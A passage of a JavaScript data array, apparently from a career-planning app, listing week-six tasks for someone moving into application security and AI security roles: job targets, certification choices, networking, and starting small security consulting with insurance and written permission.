        hours: 3,
        tag: "Job Search",
        summary:
          "Skip generic 'Junior SOC Analyst' listings. Your main targets are Application Security Engineer, Product Security Engineer, DevSecOps Engineer and Security Software Engineer, ideally at teams shipping AI features.",
        actionSteps: [
          "Use the Job Tracker tab to track 15 applications across Canadian banks/fintechs, telecoms, Canadian tech hubs, and Remote US companies.",
          "In each application, lead with your AppSec work and point to AgentGuard as proof you can also secure AI systems.",
          "Send a short, direct note to hiring managers/security leads linking your AgentGuard Threat Model & 3-min demo."
        ]
      },
      {
        id: "w6_t5",
        title: "Decide Based on Market Signal: Optional AWS Security Specialty or CAISP",
        hours: 1.5,
        tag: "Strategy",
        summary:
          "Let real interview conversion rates guide whether you need a paid credential.",
        actionSteps: [
          "If landing technical interviews right away: save your money and ask your new employer to sponsor CAISP or SANS SEC545.",
          "If Canadian bank/enterprise HR screens filter you out pre-interview: schedule AWS Certified Security – Specialty (SCS-C03, ~$300 USD)."
        ]
      },
      {
        id: "f6_t1",
        title: "Add 5 Senior AI Security roles as stretch targets, and follow up on your internal move",
        hours: 2,
        tag: "Job Search",
        summary: "Senior AI Security roles are few and usually want proven security experience, so treat them as stretch goals. Your internal champion work from Phase 1 is now your strongest lead.",
        actionSteps: [
          "Add 5 Senior AI Security or Agentic Defense roles to the Jobs tab alongside your AppSec applications.",
          "Ask the security team you have been helping since Phase 1 about openings or a transfer."
        ]
      },
      {
        id: "f6_t2",
        title: "Offer one small security review to a founder on your stack",
        hours: 3,
        tag: "Consulting",
        summary: "Founders on Next.js, Supabase or Firebase are the easiest first clients: you have already audited that stack across your own apps.",
        actionSteps: [
          "Offer a fixed-scope review using your audit script from Phase 3.",
          "Ask for a written testimonial only if they are genuinely happy."
        ]
      },
      {
        id: "f6_t3",
        title: "Get professional liability insurance before any paid review",
        hours: 1,
        tag: "Consulting",
        summary: "Required before you touch a client’s systems for money.",
        actionSteps: [
          "Get quotes for professional (errors and omissions) liability cover.",
          "Use a written scope and permission letter for every engagement."
        ]
      },
      {
        id: "f6_t4",
        title: "Use your OWASP and BSides contacts for your job search",
        hours: 2,
        tag: "Visibility",
        summary: "You have been going to meetups since Phase 1. Now turn those contacts into referrals.",
        actionSteps: [
          "Tell the people you have met that you are applying, and ask who is hiring.",
          "Bring your public write-up and be ready to talk through one bug you fixed."
        ]
      }
    ]
  }
];
